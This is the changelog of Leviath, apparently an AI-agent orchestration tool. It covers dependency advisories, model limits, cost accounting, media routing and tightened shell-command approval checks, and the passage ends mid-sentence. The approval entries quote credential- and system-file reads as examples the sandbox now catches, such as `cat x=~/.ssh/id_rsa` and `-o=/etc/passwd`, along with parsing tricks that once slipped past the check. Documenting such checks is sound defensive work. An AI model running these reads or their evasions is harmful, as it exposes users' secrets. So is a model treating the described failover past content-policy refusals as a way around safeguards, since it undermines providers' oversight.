# Changelog

Notable changes to Leviath. Versions follow [semver](https://semver.org); the
workspace publishes in lockstep, so one version covers every `leviath-*` crate
and the `lev` binary.

Release binaries ship through the alpha, beta, and stable channels described
in [the release docs](https://leviath.dev/docs/releases); each versioned
GitHub release also carries auto-generated notes listing the merged pull
requests since the previous version. A channel publishes only when the version
below it has moved, so the headings here and the releases on GitHub are the
same list.

## Unreleased

### Fixed

- **Security.** serde_json is 1.0.157, past RUSTSEC-2026-0649, RUSTSEC-2026-0650 and
  RUSTSEC-2026-0659: parsing untrusted JSON into a `Value` could overflow the stack. serde,
  serde_core and serde_derive are 1.0.228 and pin-project-lite is 0.2.19, off the versions
  crates.io has yanked. serde 1.0.230 is held back: its derive no longer marks the impls it
  generates as derived, so the 100% coverage gate counts them.
- GPT-6 models on the `openai` provider have their real limits: 922,000 input and 128,000 output
  tokens. They were sized at 8192 and 4096, so a run that reached one, often by failing over from
  another provider, stopped with "Token limit exceeded". They also take a stage's reasoning
  effort now.
- A model OpenAI serves that this build does not name is sized at 272,000 input and 128,000
  output tokens, where it was 8192 and 4096.
- Other limits corrected against the vendors' published figures: GPT-4o, o1, the GPT-5 chat
  snapshots, `gpt-5.6-cyber`, Claude Opus 4.5 and Sonnet 4.5 and older Claude 4 models (200,000,
  where they were 1,000,000), Grok 4.7 and Grok Code Fast, and Muse Ember.
- The weekly table refresh fails when a published model has no built-in limits or the wrong
  ones (`cargo xtask prices --windows`).

### Changed

- Dates and the local time zone come from the `time` crate, and `chrono` is no longer a
  dependency: RustSec lists it as unmaintained (RUSTSEC-2026-0543). What `lev` prints is the
  same, with one exception: the timestamp inside a `lev rage` bundle is now to the second.
  `leviath_core::clock` holds the calendar helpers, and `leviath_core::duration::now_millis`
  is new.
- **Security.** url is 2.5.9, past RUSTSEC-2026-0592: `Url::origin()` on a deeply nested
  `blob:` URL recursed without limit and could overflow the stack.
- Run files move to layout 10, in which a failed run's status holds the kind of failure beside
  the sentence (#1136). Layout 2 to 9 files are upgraded in place when the daemon starts, the
  file as it was kept in the run's `legacy/` folder as `run.v<N>.lvr`. A run that failed before
  the upgrade keeps its sentence and has no kind.
- `lev run show --json` prints a failed run's status as `{"Error": {"message": ..., "kind": ...}}`,
  where it was `{"Error": "..."}` (#1136). A row of `lev ps --json` keeps its shape and gains
  `kind` inside `status.Error`.
- An "allow for this run" covers more of the shell lines it is given for, so the same line does
  not ask twice (#1118). Four things change in what the check on a line's paths lets through:
  - A short flag with `=` is read as its value, the way a long one is: `-gdir=res://tests` no
    longer counts as the path `/tests`. The value is still checked, so `-o=/etc/passwd` asks.
  - A word spelled `scheme://rest` is not read as an absolute path at its `//`. It is checked as
    written and as `rest`, so `x:///etc/passwd` still asks. A `file:` URL is now read as the path
    it names, which it was not before: `cat file:///etc/hosts` asks.
  - A program that opens no file named in its arguments (`echo`, `printf` and the rest of that
    list) may be handed a plain parameter expansion such as `$HOME` or `${pipestatus[1]}`. A
    substitution, arithmetic over a variable, `${!name}`, an assignment and zsh's evaluating forms
    still ask. This lets `echo`, which is on the default safe list, print any environment variable
    the shell has with no prompt; `[security] shell_env` decides which those are.
  - Inside `for NAME in <words>; do ... done`, a loop variable whose list is spelled out is checked
    as each of its values. After the loop, or with a glob or an expansion in the list, or when
    anything else on the line names the variable, it is an expansion as before.
- The check on a shell line's paths reads a word the way a program or the shell may take it apart,
  not only as it is written (#1118). Each of these ran with no prompt when the program was on the
  safe list, and now asks:
  - What stands between a word's `:`, `,` and `=` is each checked as a path: `file -m
    x:/etc/hosts f` (a colon list, whose lines `file` prints back), `cat if=/etc/hosts`, and
    `cat x=~/.ssh/id_rsa`, where bash expands the `~`. A part that is an absolute path with
    nothing at the root of the file system to open is not a read, so `12:30`, `key:value`,
    `host:8080` and a URL inside a `grep` pattern change nothing.
  - A backslash at the end of a line joins it to the next before the shell reads a word, so
    `cat sub/.\` with `./x` on the next line read `sub/../x`, and the two halves of an option or
    of a `$(` could be joined the same way. Such a line is now unreadable when the backslash
    stands inside a word, against a redirect, or at the end of a line of an unquoted heredoc. A
    line broken after a space, a `;`, a `|` or a `&` is read as before.
  - A word zsh rewrites is not placed as written: `cat =ls` reads `/bin/ls`, and `cat f<1-5>` is a
    glob there, so the first cannot be placed and the second makes the line unreadable. zsh's
    `***/x`, which walks through symlinks, and its two-name `cd old new` are not followed either,
    and a parenthesis straight after a program's word is a glob there (`cat x(id|ps)` opens `xid`
    or `xps`), so that line asks.
  - A line that changes how the shell expands words (`setopt`, `unsetopt`, `emulate`, `shopt`, or
    a `set` option other than `-e -u -x -v -f -C` and `-o` with errexit, nounset, pipefail, xtrace,
    verbose, noglob or noclobber) is never covered and records nothing. `set -euo pipefail` is
    unaffected.
  - Arguments that make a safe-listed program read files the line does not name count as outside:
    BSD `grep -S`, `diff -r`, `diff` on a directory, `file -f`, `wc --files0-from`,
    `du --files0-from`, `strings @file`, and a `jq` program that uses `import`, `include` or
    `modulemeta`. `file -C`, which writes a compiled magic file, and
    `git branch --edit-description`, which opens an editor, are refused the way `git --output`
    is. Each is found however the option is spelled: a long one by any prefix of its name
    (`file --comp`, `git branch --e`), a short one in a cluster (`file -bC`), and the program by
    its own name whatever directory it is run from.
  - `pgrep`, `hostname` and `ps` have their arguments checked as paths like any other program:
    `pgrep -F` and `hostname -F` open the file they are handed.
- A shell line is read the way the shell reads it, or it prompts (#1118). When the reader cannot
  be sure where a word or a command starts, the line records nothing and asks every time:
  - A comment is skipped to the end of its line, whatever it holds. A quote inside one used to
    be read as opening a string.
  - A `$(...)` ends at the parenthesis that closes it. One between quotes, behind a backslash or
    in a comment does not close it.
  - Quoting the shells do not read alike makes a line unreadable: a `$'...'` with an escaped
    quote in it, and a `${...}` with a quote between its braces.
  - So does a redirect only zsh spells: `>!`, `>&|`, `&>|` and their appending forms.
  - A variable bound without an `=` is keyed like any other: the variable of a `for` or
    `select` loop, the names handed to `read`, `mapfile`, `readarray` and `getopts`, and the
    one `printf -v` assigns. An ordinary lower-case loop variable (`for f in a b`) needs no key.
    An expansion that assigns (`${NAME:=value}`, `$((n++))`) keeps the line from being keyed.
    `read` used to be approved as a program named `read`; it is now approved by the variables
    it sets.
  - `for x do cmd` names `cmd`, which used to go unnamed, and `jobs` is a program like any
    other, since `jobs -x` runs one.
  - A `cd` after a loop has started is not followed, and the line asks.
- A line that hands a program one exact path outside the working directory can be approved for
  the stage or the run (#1118). `test -x /opt/tools/godot` used to record nothing. It now offers
  `Allow test with /opt/tools/godot (outside the working directory) for this run`, and the grant
  covers that program with that path: another path, a path under or above it, and another program
  with the same path all ask. The path is recorded with its symlinks and `..` resolved. The safe
  list never covers a path outside, and `outside_workdir = "deny"` refuses the line whatever was
  granted. A path outside in an option, a redirect, a glob or a `cd` records nothing, as before.
  The grant is one more key in the run file's existing list of grant keys, so the file's layout
  does not change.
- **Breaking.** The scoped options of a tool approval name every key they grant. The label used
  to stop at three and count the rest (`Allow cp, curl, mkdir +2 more for this run`). A line that
  records nothing now says why in the label, naming the word, as in
  ``Allow for this run (nothing reusable: `$GODOT` names the program at run time - it will ask again)``.
  A client that matched those labels as text should read `answer_options[].id` instead, which has
  not changed.
- An open tool approval carries `grant`: every key an approval for the stage and for the run would
  record (`key`, `kind`, `label`, and the `program` and `path` it names), and `blocked`, each word
  of a shell line that keeps it from recording anything, with a `reason` and a `detail`. It is on
  `GET /api/runs/{id}/interaction`, in `lev interactions --json`, on `InteractionOutput.grant`
  over GraphQL and in the `interaction_needed` event. `lev interactions <id>` lays the keys out a
  line each, and the dashboard's prompt grows to show every wrapped option.
- **Breaking, library.** `leviath_core::interaction::InteractionRequest` gains a `grant` field and
  `GrantKeys` gains `blocked`, so code that builds either with a struct literal needs the new
  field. `ApprovalGrant`, `GrantKey`, `GrantKeyKind`, `GrantBlocker`, `GrantBlockerReason`,
  `outside_path_key` and `outside_path_of` are new. `leviath_runtime::control_socket::Streamed::Event`
  holds its event in a `Box`, since an event carrying a request is larger by that field.
- **Breaking.** A run's cost is exact or it says it is not. Every model call a run sends is
  recorded, whether it answered, failed after it was sent, or was cut off by a deadline, a
  cancel or a daemon that stopped, and each call's cost is in one of three classes: reported
  (the provider stated the amount billed), computed (the reply's whole usage at the rate table)
  or unknown, with the reason. Nothing is estimated: a run with one unknown call has no total.
  A call that never left the machine costs nothing and is not counted (#1115).
  - A failed, cut or cancelled call is settled where it ends. Usage the provider finished with
    before the failure is its cost. OpenRouter's `GET /generation?id=` is read for the amount
    charged, by the id in the call's first header; the whole lookup ends within 15 seconds. A
    request refused outright with 401, 402, 404 or 429, with no reply opened and no usage
    arrived, was never run and costs nothing; Google and OpenRouter charge no request they
    answer with an error, at their own endpoints. Anything else is unknown, a status named
    inside a reply that had begun (streamed, or an error inside a buffered reply) and a request
    that was sent twice included.
  - A call in flight is not unknown. While a run is going, a call that is out is counted in
    `calls_in_flight` and nowhere else, `cost_usd` stays what the calls that landed came to, and
    `cost_is_exact` is false until it lands: a run polled in the middle of a call shows a dollar
    figure and a count. `calls_in_flight` is on the run record, each stage and each visit, REST
    `tree-status` has it with `subtree_calls_in_flight` (also on `GET /api/runs/tree`), GraphQL
    `CostBreakdown` has `callsInFlight`, and `lev stages` and the dashboard show the figure so
    far with how many calls are in flight.
  - A call still out on a run that has ended is `not_settled`, an unknown like any other, until
    its cost is settled: a few seconds while a lookup runs, and until the next start when the
    daemon stopped in the middle of one. A finished run stays loaded while a call of its own is
    in flight, and for up to 30 seconds from when that call began to settle, and a paused run is
    not paged out while a call of its own is out. A call that reports after its run was unloaded
    is written to the run's file. A daemon that stops does not wait for a lookup in flight; the
    call stays on the run's list in its file and is settled at the next start, for a finished
    run as well as one that is brought back. One call is one record, whichever of those settles
    it. A fork takes none of its source's calls or jobs.
  - A figure Leviath worked out is never labelled as the provider's. Media costs computed from
    unit prices (Veo, Sora, speech, transcription, Meta and Bedrock images, Lyria) are computed,
    not reported, and are priced by what came back: the seconds a finished video says it has, or
    that its MP4 plays for. A media reply with no quantity, and a reply with no usage at all, is
    unknown rather than $0.
  - The rate table prices only what it was written for. A row covers the model it names and its
    dated snapshots, not a model that shares its family name. The table is the vendor's own
    endpoint's: behind a `base_url` of your own, only a `[model_capabilities]` rate prices a
    call. A reply that names a service tier other than the ordinary one, counts audio or image
    tokens, or ran a server tool is unknown. Anthropic's hour-long cache write is priced at twice
    the input rate. A reply is priced by the model it says answered. On OpenRouter with your own
    upstream key, the cost is OpenRouter's fee plus the upstream's charge.
  - `cost_is_exact` now means no call is unknown and none is in flight, where it meant every
    call was reported.
    `unpriced_calls` is `unknown_calls` on the run record, each stage and each visit, with
    `unknown` beside it counting the calls by reason, and `reported_calls` and `computed_calls`
    on the run. REST `tree-status` has `subtree_unknown_calls` and `subtree_unknown` in place of
    `subtree_unpriced_calls`. GraphQL `CostBreakdown` has `reportedCalls`, `computedCalls`,
    `unknownCalls`, `unknown { reason explanation calls }` and `includesChildren` in place of
    `unpricedCalls`; a run's own `cost` leaves its child runs out and says so. The raw run-file
    types have `StateSpend.unknownCalls` and `unknown` in place of `unpricedCalls` and
    `costUnknown`, `ending`, `costClass` and `providerCallId` on an inference step, `sent` on a
    failed attempt, and `openCalls` on a state.
  - `lev stages` no longer marks a computed cost with `~`. It prints the run's own cost under
    the table with what it rests on, and `--calls` lists every call. The dashboard header shows
    a run's cost. A charge too small to show in four decimals is printed to six, so it does not
    read as free.
  - Run files move to layout 9. Layout 2 to 8 files are upgraded in place when the daemon
    starts, the file as it was kept in the run's `legacy/` folder: each call a layout-8 file
    recorded reads as answered, and a call it counted unpriced is unknown for want of a price.
  - A summary made by a `summarize` context transform is billed to the run. Its calls were not
    recorded at all.
  - A media job that outlasts its stage's deadline is kept, and the call made again picks it up
    rather than submitting, and paying for, another. The attempt that stopped waiting records
    nothing and stays listed as the job's account, so one job is one cost: the attempt that
    picks it up records what it came to, and a job the run gives up on (another model answered
    in its place, the run ended or was continued, a finished run still held it when the daemon
    started) is recorded once as a call that was cut off, `$0` on rates that charge nothing and
    `no_lookup` otherwise. A run that has ended holds no job.
  - The WebSocket `agent_spend` frame's `complete` now says whether the total is the run's
    whole cost so far, the same question `cost_is_exact` answers: the cost of every call is
    known and none is out. It used to say whether every call could be priced. The frame has
    `calls_in_flight` beside it, and GraphQL's `SpendThresholdCrossedEvent` has `callsInFlight`.
  - The run index is rebuilt once after the update, since what a run's summary says of its cost
    changed meaning.
- **Breaking, library.** `TokenUsage` has a `terms` field (`CallTerms`) and `cost()`, which
  answers a `CallCost`. `CostTotals::unpriced_calls` is `unknown`, an `UnknownCalls`, and
  `is_exact()` is true when it is empty. `ModelPricing` has `cache_write_1h_per_mtok` and
  `unpriced_above`. `Provider` gains `call_usage` and `bills_no_error_answer`, both defaulted.
  `leviath_providers::call_trace` and `leviath_providers::settle` are new, as is
  `leviath_core::cost`. `StageCall` carries a `CallCost` in place of `cost_usd` and
  `cost_reported`. In `leviath_runtime::state`, `Spend` holds `unknown` in place of
  `unpriced_calls` and `cost_unknown`, `RunEvent::Inference` has `ending` and
  `provider_call_id`, a failed `AttemptOutcomeState` has `sent`, and `RunState` has
  `open_calls`. `RunMeta`, `StageRecord` and `StageVisitRecord` have `calls_in_flight`, and
  `WorldEvent::Spend` has it too. `JobLog::keep` and `CallTrace::on_job` are new.
- A stage that declares `image/png` and draws through OpenRouter's Images API gets a PNG. The
  declared type never reached the gateway, so `flux-3-image-klein` and `flux.2-flex` answered in
  their default JPEG. The first declared type whose format the model's entry in
  `GET /images/models` lists is now sent as `output_format`; that listing is read beside `/models`
  when the catalogue is primed. A model that lists no format, a type it does not list, a wildcard,
  or a listing that could not be read asks for nothing, as before, and a stage's own
  `output_format` always wins (#1121).
- An OpenRouter image model served only on OpenRouter's Images API (`black-forest-labs/flux-3-image`,
  `flux-3-image-klein` and the others its listing names under `/api/v1/images` alone) is drawn
  there, with the stage's prompt and reference images, and priced at the cost the reply reports.
  It was sent to Chat Completions, which refuses it with a 404 ("cannot be used with the
  chat/completions endpoint"); Leviath read that as a short outage, tried it four times with
  backoff on every call and moved to the next model. Which models go there is read from the listing's
  `endpoints`, and with no listing the refusal itself sends the call there. A refusal of that kind
  that nothing can reroute is now `wrong-endpoint`: not retried, and the call moves to the next
  route, saying the model does not work on that endpoint.

- A stage that asks a model for the media it makes is offered no tools, on every provider. The
  rule was each vendor's listing, and an image model listed as calling tools
  (`google/gemini-nano-banana-2.1` through OpenRouter) answered an image stage with four tool
  calls and an image apiece. The image, video or audio a model returns is the stage's output; a
  text model on a media stage keeps its tools.
- A model that cannot call tools is no longer told to use them. The built-in nudge ("You have
  tools available...") is skipped when the stage's model takes no tools, so a transcription or
  image model's text reply is its answer the first time. It was sent back until the nudge budget
  ran out, each one a paid call. A nudge the blueprint words itself is still sent.
- A media stage stops after three replies that made nothing. A stage that makes an image, a video
  or audio and gets a reply with none is sent back twice and then fails, whatever its
  `max_iterations`, with an error naming what the last reply held (each part by type and size, and
  how much text). It used to be let go after three nudges and then asked three more times for
  `submit_output`, each one a paid generation (#1100).
- `lev setup` says when a provider is configured and not in the provider priority. The Review
  screen lists each one before the config is written, and the closing summary, in the wizard
  and with `--non-interactive`, warns about each one, because a provider outside
  `provider_order` runs nothing until `lev providers order` or the priority modal lists it.
- **Breaking.** `default_provider` is gone, and `[providers] provider_order` is the one setting
  that decides where a stage runs. A provider is set up once it is in that list:
  only listed providers serve a model a blueprint names with no provider, in that order, and
  `override_model`, `fallback_model` and a bare `--model` are asked of the first one. Nothing is
  assumed in its place, `anthropic` included. With the order empty a stage that leaves its route
  open is refused at spawn with `no provider is set up`, naming `lev setup` and
  `lev providers order <name>`, and a stage that lists no model at all is refused unless
  `override_model` or `fallback_model` supplies one (#1099).
- **Breaking.** The same rule holds for a stage that names its provider. An entry such as
  `openai/gpt-5.5` is passed over while `openai` is configured and not in `provider_order`, the
  way it is while `openai` has no key: the stage moves on to its next model, your
  `fallback_model` or the `fallback_order`, and is refused at spawn, naming the provider and the
  setting, only when nothing else is left. A `fallback_order` entry on a provider outside the
  order is skipped, and `--model provider/model` on one is refused. If a blueprint of yours names
  a provider you have a key for and never listed, add it with `lev providers order`.
  `lev providers` marks a configured provider that is not in the order, `lev doctor` names it in
  its `config` line and fails `resolve` for a `--model` on it, and `lev validate` counts such an
  entry as unreachable. An embedded world needs `AgentWorldBuilder::provider_order` to name
  every provider its stages run on; a provider that is registered and not named runs nothing.
- A config that still has `default_provider = "x"` keeps routing where it did: it loads with `x`
  as the first entry of `provider_order`, ahead of whatever the order already held, and the load
  and `lev doctor` say so. `lev update` rewrites the file, as does any save. A config with no
  such line and no order has no provider set up, since the `anthropic` it used to imply is no
  longer assumed: run `lev setup`, or `lev providers order anthropic`.
- **Breaking.** The config API follows. `default_provider` is off `GET /api/config`, and a
  `PUT /api/config` body that sends it is a 400 naming `provider_order`, with nothing written.
  GraphQL loses `RoutingConfigOutput.defaultProvider` and `ConfigWrite.defaultProvider`. To take
  a machine back to no provider, send an empty order: `set: { providerOrder: [] }`, or
  `"provider_order": []`. The `config.provider_order_only` capability announces all of this.
- **Breaking.** `lev setup --non-interactive` adds each provider its flags configure to
  `provider_order`, and refuses, writing nothing, when the result would have no provider in the
  order; it used to warn and write the file. The wizard writes the whole priority even when it
  holds one provider. `lev providers list --json` has no `default_provider`, and
  `lev providers order --clear` leaves no provider serving a bare model name.
- **Breaking, library.** `AgentWorldBuilder::default_provider` is replaced by
  `provider_order`, which takes the list; `override_model(provider, model)` puts its provider
  first in it. `ModelDefaults` has no `provider` field and gains `head()`, and `UserSettings` has
  no `default_provider`. `ProviderRegistry::warm_models` takes the script providers to include
  as a slice.
- The seven bundled agents that summarise on a bare model name each move up a patch version,
  for a comment that named the old setting.
- **Breaking.** For embedders: `leviath_core::context::message_breakpoint` is replaced by
  `message_breakpoints(messages, repeated, prefix_held)`, which marks the newest message and the
  end of what the previous request sent, and only when the previous request sent the same system
  prefix and there are at least two messages. `MAX_SYSTEM_CACHE_RUNS` is now 2, beside the new
  `MAX_MESSAGE_CACHE_BREAKPOINTS` (2), so the two add up to Anthropic's four; the Anthropic and
  OpenRouter providers place at most that many system markers. `context::continuation` renders
  what a block region gained as a turn, and `context::is_note` says which sliding-window entries
  can be sent after the history. `leviath_runtime`'s `AssembleMeta` takes a `frame` (pass `None`
  to assemble the window afresh) and `AssembledContext` hands back the `PromptFrame` for the
  stage's next request.

### Fixed

- A video stage on an OpenRouter model is sent the stage's images (#1145). The job carried the
  prompt alone, so a clip could not start from a picture. The first image now goes as the clip's
  first frame, and the last as its last frame on a model whose entry in `GET /videos/models` lists
  `last_frame`; a model that lists no frame images is sent every image as a reference. A stage
  with no images sends the request it did before.
- A prompt a provider refuses under its content policy moves the call to the next model in the
  stage's list instead of ending the stage. An image stage listing five models stopped at the
  first one's 400 ("response was filtered due to the prompt triggering our content management
  policy") for a harmless prompt, with four models untried. Such a refusal is now
  `content-filtered`: read from the error's `code` or `type` (`content_policy_violation`,
  `content_filter`, `moderation_blocked`), from OpenRouter's moderation 403 (`metadata.reasons`),
  which was read as a key not allowed the model and counted against the provider, or from the
  well-known wordings. It is not retried on the same model, the prompt is sent on as written, and
  when every model refuses the stage's error names each route as `(content-filtered)`. Any other
  bad request still ends the stage.
- A graph with a stage on a model that counts no tokens can hold context again. A provider reports
  a context window of 0 for such a model (every video model on OpenRouter, for one), and the stage
  was planned with that window, so each region it shared with the graph's other stages was sized
  as a share of nothing: every write to one was refused with "Content exceeds token budget: N > 0",
  from the first stage on. A window of 0 is now read as one nobody supplied, and the stage is
  sized from the fallback window, as a stage on an unknown provider is. A run started before the
  fix keeps the budgets it was planned with; start it again.
- A conversation that loses turns in the middle of a stage keeps the stage's system prompt cached
  (#1139). When the dialogue evicted its oldest turns, was compacted, or a turn in it was rewritten,
  the prompt frame started over: the system prompt was laid out again with every region's gain in
  place, everything behind its stable start was written to the cache again (about 40,000 tokens a
  time in a measured review stage), and the messages went out uncached. The frame now keeps its
  system blocks when only the dialogue (or the messages leading it) changed, sends the region
  gains it still owes ahead of the dialogue, and marks only the last message, so the system prompt
  is read back whole and the dialogue is written once. A region rewritten in place, a checklist
  that gains an item, and the other changes a turn cannot say still show the window afresh.
- On a model that takes cache markers through OpenRouter, a marker no longer changes the shape of
  the message it sits on (#1139). A marked text turn went out as a one-part list and an unmarked
  one as a string, so when the next request moved the marker to a later message, the message it
  left changed its bytes ahead of the entry that request meant to read. Text now goes out as
  parts whether marked or not, and a marker only adds `cache_control`. The same holds for system
  blocks: one the marker leaves when a growing region gains a chunk no longer turns from a list
  into a string. A model without markers is sent exactly what it was before.
- An image or video stage whose `prompt_regions` name a region holding a stored picture has its
  prompt again. The prompt held the picture's stand-in line, and a route that reads the prompt
  off the request (OpenRouter's Images and Videos APIs among them) took any text containing a
  stand-in for the picture's pointer, so the whole prompt was dropped and the call refused with
  "needs a prompt: the stage handed it no text" whenever a picture was attached. Only a line that
  is a pointer and nothing more (the stand-in alone, or behind `[region]` or `[region / key]`) is
  left out now, and the stand-in line of a picture the request carries is no longer sent to the
  model as words: the picture goes as the part it is.
- A media stage that fails for making none of its media quotes the model's own words and opens
  with a tag a caller can match (#1136). After three replies without the image, video or audio the
  stage makes, the error gave only how many characters the last reply held, though the nudge sent
  back to the model had quoted them, and the only way to tell this failure from any other was to
  read its sentence. It now quotes the last reply, shortened as the nudge shortens it and on one
  line, and its text opens with `[no-media]`, written like the provider failure tags. Nothing
  reads that tag as a provider failure, and the stage still ends after the same three replies.
- `submit_output` records the file a run wrote, not an input it was fed under the same name. A
  run given `level-1-map.json` that wrote its own `levels/level-1-map.json` and submitted that
  path had the input recorded as the artifact, and its own file written beside itself as
  `levels/level-1-map-<sha8>.json`: an artifact's name was looked up among every stored part in
  the window, the run's attachments and inputs among them, before the working directory. Only a
  part the run produced (a tool's result, a model's answer, a worker's file handed up) answers a
  name now. A part is given when it was seeded (at the run's start, on entering a stage's own
  layout, or reseeded when the run is continued) or when a person sent it (a message's files and
  the file in an answer to a question the model asked). Each such entry is marked given where it
  is written, and the mark is kept in the run's file; for a run saved before the mark, the
  digests of its spec's seeds stand in for it. The same bytes are given
  wherever else they turn up. The copy of an earlier answer's files in `final_output` answers
  nothing either, so a stage sent back to fix a file records the fix. A name with nothing at its
  path that matches only something given is refused, saying exactly that (#1132).
- `submit_output` records the file a run reworked, not an older version of it held as a part
  (#1134). A part and a file can be two versions of one thing, and the part answered the file's
  name first, so the older bytes were recorded and written beside the newer file as
  `<stem>-<sha8>.<ext>`, or over it with `overwrite_artifacts` on. Three ways led there:
  - A stage attached `art/hero.png` with `context_attach`, rewrote the file, and submitted its
    path. An attached part is now marked a copy of a working-directory file, and a copy answers a
    name only when nothing is at the named path.
  - A stage exported a picture a model drew with `context_export`, edited the file, and submitted
    it. A stage submitted a drawn picture, was sent back, fixed the file `submit_output` had
    written, and submitted again; when the first refusal was the artifact's type, the fixed file
    could never be accepted. Where the run puts a produced part on disk is now recorded, by both
    tools, and at that path the file is what is recorded when one is there. Anywhere else the part
    still comes first, so a file an earlier run left behind does not stand in for it.

  Both marks are kept in the run's file, so they hold across a restart. A run saved before them
  has none, and its parts answer as they did. The given mark of #1132 is kept there too: the
  daemon's writer of the run's file dropped it, so after a restart a file a person had sent
  answered a name again.
- An output stage whose model makes files records only what the stage made as its answer (#1134).
  Every stored part in the regions its `output_routing` names was matched against its declared
  artifacts, so a file the stage attached into one of those regions, or an input seeded there,
  was handed back as the run's answer with no `submit_output` call. Neither is now, and neither is
  a produced part the stage has put on disk and reworked since. With nothing left to match, the
  stage is asked for `submit_output` as before.
- A model that answers in no text (an image, audio or video model) is sent its stage's prompt and
  nothing else, on every provider. Behind a chat route it was sent the stage's regions as system
  messages and the bare "Begin." turn: OpenRouter's `flux.2-flex` drew a 24-tile sheet that had
  nothing to do with its brief, four tiles of it the word "Begin". Which models were spared was
  a capability no catalogue reports plus a list of names; it is now read off what the model
  makes. The prompt is what a media route already read: the stage's `prompt_regions`, or else the
  conversation's text, or else its regions' text. A request to such a model that holds nothing
  but "Begin." is refused before it is sent, and the stage fails saying why (#1116).
- A spawn refused for a validator tool set to `ask` now says what would let it run. For an MCP
  tool the hint said to write `<tool> = "allow"` in `tool_permissions`, which a graph cannot do
  (it may loosen only `web_search` and `web_fetch`, unless the user opted in), so a graph that
  already said it was sent in a circle. The hint now names the spawn's `launch.allow` and, for an
  installed blueprint, the user's `[agent_tool_permissions.<name>]` and `[security]
  allow_blueprint_permissions`, and keeps the old advice only where it works.
- An MCP server the daemon starts for a spawn that does not go ahead no longer runs until the
  daemon stops. A blueprint's own server is started before the spawn is bound, since the stage's
  tools are bound from the list it gives, and a spawn refused at binding (a validator tool set to
  `ask`), at resolving, or while its run file was written left the process behind, as did a spawn
  only checked, the servers of a parent's fan-out workers, a fan-out worker never placed, and an
  unfinished run that could not be resumed at start. A server is now held by whatever needs it,
  a spawn while it starts and a run while it is in the world, and once nothing holds it, it is
  torn down after `[limits] mcp_idle_disconnect_secs` like the server of a run that ended. A server
  a live run declares stays up (#1110).
- A run paged back in, or continued, after its own MCP servers were torn down starts them again
  before it is bound. It was held instead, for an MCP server "no longer configured or connected".
- Media models are routed by what they make, after a sweep of every model Google, OpenRouter,
  OpenAI and Meta list:
  - Google's `gemini-nano-banana-2.1` was run as a chat model and failed on its token budget. A
    Google model is a media model when the modality table says it makes images, audio or video,
    whatever it is called.
  - Google's `gemini-3.5-transcribe` refused the chat route's function declarations and system
    instruction. It is sent its audio and the prompt alone, and answers in text.
  - OpenAI's `gpt-audio`, `gpt-audio-mini` and `gpt-audio-1.5` were refused as "not served". They
    run on Chat Completions: in speech for a stage that declares audio output, in text for one
    that hands them audio, and a stage with audio on neither side fails before sending, since
    OpenAI refuses it.
  - OpenRouter's image-only and video-only models (`black-forest-labs/flux.2-klein-4b`,
    `bytedance/seedance-2.0-mini` and the rest) were unknown to Leviath, because the plain model
    listing leaves them out. The listing is now read with them in it.
  - OpenAI's audio models through OpenRouter (`openai/gpt-audio`, `openai/gpt-audio-mini`)
    failed every call: OpenAI streams `pcm16` alone and refused the `mp3` or `wav` asked for, and
    its stream never says it finished, which read as a dropped connection. The samples are asked
    for as `pcm16` and kept as a WAV, the spoken words are read from the audio's transcript, and
    a stream that ends on `[DONE]` with audio in it is a finished answer.
- An audio part made through OpenRouter is named with its extension (`audio-<sha>.mp3`).
- A GraphQL subscription older than `request_timeout_secs` no longer answers its events with
  `request took longer than 30 s` (`REQUEST_TIMEOUT`). The deadline was taken from when the
  subscription opened, so once it was older than that, any event whose resolution had to wait
  at all (a `run` read off the run index, say) came back as a timeout instead of data. A
  subscription has no deadline of its own now; each event gets `request_timeout_secs` on a
  clock that starts when that event does, and one stuck past it is a timeout in its place
  while the events after it still arrive.
- Google's omni video models (`gemini-omni-1.2-flash`, `gemini-omni-1.1-flash`) run. They were
  sent as chat models, with the stage's `submit_output` declared, and Google refused the request
  with `Function calling is not enabled for this model`. They are media models now: sent the
  prompt and the stage's parts with `response_format = {type = "video"}` and no tools, and the
  clip in the answer becomes the stage's part. `duration`, `aspect_ratio`, `resolution` and
  `seed` are read from the stage's parameters (#1100).
- A video model reached through OpenRouter returns its video. Chat Completions answers such a
  model with text and bills the clip without returning it, which a `require_output` stage then
  repeated up to its iteration limit. A stage that declares `video/*` output on a model
  OpenRouter lists as making video now runs as a job on OpenRouter's Videos API: started, polled,
  downloaded, and priced at the cost the job reports. A job interrupted by a restart is picked up
  again, not started twice (#1100).
- A stage's conversation caches again on Anthropic models through OpenRouter, and its prefix
  holds still on every route. Tool routing writes results into regions (`read_file` into
  `codebase`, the shell into `test_results`), each region is a system block, every
  `sliding_window` region other than `conversation` (`decisions`, `changelog`) is sent as turns
  ahead of the dialogue, and all of that comes before the conversation. So almost every call
  changed the prefix and rewrote the rest of the system prompt and the whole conversation to the
  cache at the write premium, never to be read back: a coder run read about 15k tokens from cache
  per call and wrote 20k to 30k. A stage now keeps everything its first request sent ahead of the
  dialogue, and what any region gains after that reaches the model after the turns that were there
  when it was gained: a block region's gain as a user turn headed the way its continuation chunks
  are (`[codebase continued]:` for a compacting region, `## plan (continued)` for a pinned one), a
  sliding window's notes as the turns they would have been in place. Each request repeats the
  previous one and only appends, and a call and its result are never split by an added turn, since
  orphaned tool calls are stripped before any of this is counted. The model sees every
  result once and the region budgets bound what is sent as before. A change that is not an append
  (a re-read that replaces an entry, `context_write`, compaction, a cleared, evicted or hidden
  region, a checklist or script region that re-renders, a conversation that lost a turn) shows the
  window afresh once, as every call did before. Through OpenRouter the message cache markers move
  to the newest message and to where the previous request ended, so the conversation is written
  once and read on every call after; they used to sit four messages from the end, and the first
  request and a one-message request now mark nothing. The Anthropic provider still places its own
  message markers on a stride of content blocks, and Bedrock keeps one cache point, so there the
  turns since the newest marker still go out uncached. For a Mistral model, which refuses a user
  turn after a tool result, the turn's text joins the tool result, marked or not. Captured requests record
  assembly version `2`.
- Approving a compound shell command "for this run" covers the whole command for the rest of the
  run. When part of the line already held a stage approval (say `node` in
  `node --check app.js && npm test`), the run approval recorded only the rest, so the same line
  asked again as soon as the run left the stage. The run option records, and its label names,
  every command a run grant or the safe list does not cover: `Allow node, npm test for this run`.
  The stage option still names only what nothing covers yet (#1095).
- The Responses providers (`openai`, `meta`, `codex`, `xai`) no longer hide a refusal. Refusal text
  (`response.refusal.delta`, or a refusal content part) streams as ordinary text and the turn
  finishes as `Unknown("refusal")`; a `response.incomplete` with reason `content_filter` finishes as
  `Unknown("content_filter")` instead of `TokenLimit`. Buffered calls agree, as they collect the
  same stream.
- The daemon no longer writes the same warning to its log every two seconds. A
  `[model_providers]` `retention` or `zero_retention_request` word it could not use, or a
